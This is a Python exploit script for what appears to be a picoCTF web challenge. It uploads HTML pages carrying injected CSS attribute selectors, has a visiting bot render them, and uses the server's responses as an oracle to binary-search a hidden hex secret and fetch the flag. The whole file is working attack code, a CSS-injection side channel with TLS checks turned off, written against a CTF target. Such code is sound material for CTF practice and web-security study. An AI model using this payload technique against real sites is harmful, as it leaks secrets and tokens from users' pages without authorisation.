#!/usr/bin/env python3
"""paper-2 CSS Oracle - Finds flag via binary search on secret prefix"""
import requests, time, urllib.parse, sys
BASE = "https://lonely-island.picoctf.net:52102"
HEX = "0123456789abcdef"
import urllib3; urllib3.disable_warnings()

def log(m): print(f"[{time.strftime('%H:%M:%S')}] {m}", flush=True)

def upload(content):
    for _ in range(5):
        try:
            r = requests.post(f"{BASE}/upload", files={"file":("f",content,"text/html")},
                            verify=False, allow_redirects=False, timeout=30)
            l = r.headers.get("Location","")
            if l: return l.split("/")[-1]
        except Exception as e: log(f"Upload err: {e}")
        time.sleep(2)
    return None

def visit(fid):
    for _ in range(180):
        try:
            r = requests.get(f"{BASE}/visit/{fid}", verify=False, timeout=15)
            t = r.text.strip()
            if "visiting" in t: return True
            if "not found" in t: return False
        except: pass
        time.sleep(1)
    return False

def check_flag():
    try:
        r = requests.get(f"{BASE}/flag?secret=x", verify=False, timeout=15)
        return r.text.strip()
    except: return None

def test_group(prefix, chars):
    """Test if secret starts with prefix + ANY of chars"""
    selectors = ", ".join(f'body[secret^="{prefix}{c}"]' for c in chars)
    css = f"<style>{selectors}{{background:url(/flag?secret=x);}}</style>"
    enc = urllib.parse.quote(css)
    h = f"""<html><head><meta http-equiv="refresh" content="0;url=/secret?payload={enc}"></head><body>x</body></html>"""
    fid = upload(h)
    if not fid: return None
    if not visit(fid): return None
    time.sleep(15)
    r = check_flag()
    if r == "nice try": return True
    if r == "wrong": return False
    if "picoCTF" in str(r): return r
    return None

def find_char(known):
    """Binary search next hex character"""
    cand = list(HEX)
    while len(cand) > 1:
        mid = len(cand) // 2
        left = cand[:mid]
        log(f"  Test: '{known}' + [{''.join(left)}] ({len(left)} candidates)")
        r = test_group(known, left)
        if r is True:
            cand = left
            log(f"  => IN left group")
        elif r is False:
            cand = cand[mid:]
            log(f"  => IN right group: {''.join(cand)}")
        elif isinstance(r, str) and "picoCTF" in r:
            return r
        else:
            log(f"  Retrying...")
            time.sleep(2)
    return cand[0]

log("="*60)
log("paper-2 Exploit - Binary Search")
log(f"Target: {BASE}")
log("="*60)

# Test oracle
log("\n[Test] Oracle check...")
r = test_group("", ["0","1","2","3","4","5","6","7"])
log(f"First half (0-7): {r}")
time.sleep(65)

known = ""
for pos in range(32):
    log(f"\n--- Pos {pos} | Known: '{known}' ---")
    c = find_char(known)
    if isinstance(c, str) and "picoCTF" in c:
        log(f"\nFLAG: {c}")
        sys.exit(0)
    known += c
    log(f"  => Found: '{known}'")
    time.sleep(2)

log(f"\nSecret: {known}")
if len(known)==32:
    r = requests.get(f"{BASE}/flag?secret={known}", verify=False)
    log(f"Flag: {r.text.strip()}")
